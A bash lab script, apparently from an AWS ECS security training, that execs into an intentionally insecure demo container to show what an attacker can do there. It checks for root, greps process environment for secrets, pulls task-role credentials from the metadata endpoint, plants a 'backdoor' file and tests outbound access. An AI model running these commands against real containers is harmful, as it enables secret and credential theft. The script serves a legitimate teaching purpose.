#!/usr/bin/env bash
# Lab 03 - Part A: "흔한 설정"의 컨테이너에 들어가서 공격자가 할 수 있는 일을 직접 확인
# 전제: cdk deploy EcsDd-InsecureDemo -c insecureDemo=true  (이미지 태그 insecure 가 push 되어 있어야 함)
source "$(dirname "$0")/../../scripts/env.sh"
SVC="${PREFIX}-insecure"
TASK=$(aws ecs list-tasks --cluster "$CLUSTER" --service-name "$SVC" --desired-status RUNNING --query 'taskArns[0]' --output text)
[ "$TASK" = "None" ] && { echo "insecure 태스크가 없습니다"; exit 1; }
echo "target task: $TASK"

run() {
  echo; echo "\$ $1"
  aws ecs execute-command --cluster "$CLUSTER" --task "$TASK" --container app --interactive --command "/bin/sh -c '$1'" 2>&1 \
    | grep -v -E "^(The Session Manager plugin|Starting session|Exiting session|$)" | head -25
}

run "id; uname -a"                                                      # root?
run "cat /proc/1/environ | tr \"\\\\0\" \"\\\\n\" | grep -i -E \"pass|key|secret\""   # 평문 시크릿
run "curl -s 169.254.170.2\$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI | jq \"{AccessKeyId,Expiration}\""   # 태스크 역할 자격증명
run "echo pwned > /usr/local/bin/backdoor && ls -l /usr/local/bin/backdoor"   # 쓰기 가능한 루트 FS
run "curl -s -o /dev/null -w \"%{http_code}\" https://example.com || echo egress-blocked"   # 외부 통신
echo
echo "→ CloudTrail 에는 ExecuteCommand 1건만 남고, 위에서 친 명령은 Exec 감사 로그 그룹(/${PREFIX}/ecs-exec-audit)에만 남습니다."
echo "  aws logs tail /${PREFIX}/ecs-exec-audit --since 10m"
